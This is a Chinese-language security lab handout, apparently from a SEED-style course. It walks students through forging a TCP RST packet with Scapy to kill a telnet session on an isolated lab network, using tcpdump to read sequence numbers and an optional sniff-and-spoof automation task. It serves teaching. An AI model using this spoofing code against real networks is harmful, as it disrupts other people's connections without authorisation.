TCP RST 攻击会终止一个已经建立的连接。如果用户 A 和 B 之间有一个 telnet 会话，攻击者可以伪造一个从 A 发往 B 的 RST 数据包，把会话断开。要想成功，攻击者必须把数据包构造对：接收方会检查它的地址、端口和序列号（[复位](#concepts-resets)）。这里你和受害者在同一个局域网上，所以可以从他们的流量里读出这些值。

### 手动发起攻击

1. 在 `seed@VM` 标签页里查看 telnet 流量。`-S` 让它打印绝对序列号：`sudo tcpdump -i seednet -n -S tcp port 23`。
2. 在 `user1` 标签页里开启一个到受害者的 telnet 会话：`telnet 10.9.0.5`，然后以 `seed` 登录，密码是 `dees`。
3. 用 Scapy 写出伪造的 RST。把这个程序里的每个 `@@@@` 换成正确的值，这些值从 `tcpdump` 打印的数据包里读出来：

   ```python
   #!/usr/bin/env python3
   from scapy.all import *

   ip = IP(src="@@@@", dst="@@@@")
   tcp = TCP(sport=@@@@, dport=@@@@, flags="R", seq=@@@@)
   pkt = ip/tcp
   ls(pkt)
   send(pkt, verbose=0)
   ```

4. 在第二个攻击者 shell 里，用 `sudo python3` 以 root 身份运行你的程序。`+` 标签页会打开一个这样的 shell，即 `seed@VM (2)`，`tcpdump` 也能继续运行。
5. 看看 `user1` 标签页里的 telnet 会话。

> **Questions:** telnet 会话发生了什么？RST 的序列号是你从哪个数据包里取的？为什么选那一个？

### 选做：自动发起攻击

写一个程序嗅探这个会话，根据看到的内容构造 RST，让每个值都来自嗅探到的数据包。给 Scapy 的 `sniff()` 加上 `iface` 参数（`seednet`）。
